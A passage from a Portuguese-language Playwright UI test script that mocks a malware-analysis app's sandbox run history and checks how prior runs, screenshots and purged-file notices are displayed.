    { id: 'sb-e1-old', status: 'EXPIRED', createdAt: '2026-11-10T14:00:00.000Z', startedAt: '2026-11-10T14:00:30.000Z', stoppedAt: '2026-11-10T15:00:30.000Z', autoRun: 'DONE', autoRunAt: '2026-11-10T14:02:00.000Z', autoRunUser: 'SANDBOX\\analista', autoRunSysmon: true, autoRunError: null, analyst: { id: 'u2', displayName: 'Bruno Lima' } },
  ],
};
state.sandboxArtifacts['sb-e1-old'] = { status: 'EXPIRED', note: null, intervalS: 60, screenshots: shots.slice(0, 3), processes: null, sysmon: null };
await page.goto(ORIGIN + '/entries/e1?tab=analise', { waitUntil: 'networkidle' });
const history = page.locator('.dl-sandbox-history');
await history.waitFor();
const runSummary = (await history.locator('summary').last().innerText()).replace(/\s+/g, ' ');
expect(
  'execuções anteriores: só a outra, com quem abriu, a situação e a execução automática',
  (await history.locator('h4').innerText()) === 'Execuções anteriores (1)' && runSummary.includes('Bruno Lima') && runSummary.includes('amostra aberta automaticamente às'),
  runSummary,
);
expect('artefatos da anterior só ao abrir', (await history.locator('.dl-sandbox-artifacts').count()) === 0);
await history.locator('summary').last().click();
await history.locator('.dl-sandbox-artifacts__shots li').first().waitFor();
expect('a anterior mostra os próprios prints', (await history.locator('.dl-sandbox-artifacts__shots li').count()) === 3);
await page.locator('.hpsm-section:has(.dl-sandbox-history)').screenshot({ path: `${OUT}/sandbox-historico.png` });

// 4. Arquivo expurgado pela retencao: nao abre ambiente, mas os artefatos do ultimo continuam.
Object.assign(entries.find((e) => e.id === 'e1'), { storageKey: null, filePurgedAt: '2026-10-01T12:00:00.000Z' });
await page.goto(ORIGIN + '/entries/e1?tab=analise', { waitUntil: 'networkidle' });
await block.waitFor();
const sandboxSection = page.locator('.hpsm-section:has(.hpsm-section__head:has-text("Ambiente isolado"))');
expect(
  'expurgado: o aviso, sem abrir ambiente, e os artefatos do último',
  (await sandboxSection.innerText()).includes('expurgado') &&
    (await sandboxSection.locator('button', { hasText: /Abrir/ }).count()) === 0 &&
    (await block.locator('.dl-sandbox-artifacts__shots li').count()) === 8,
);

await browser.close();
console.log(failures ? `\n${failures} falha(s)` : '\nartefatos do sandbox: tudo ok');
process.exit(failures ? 1 : 0);
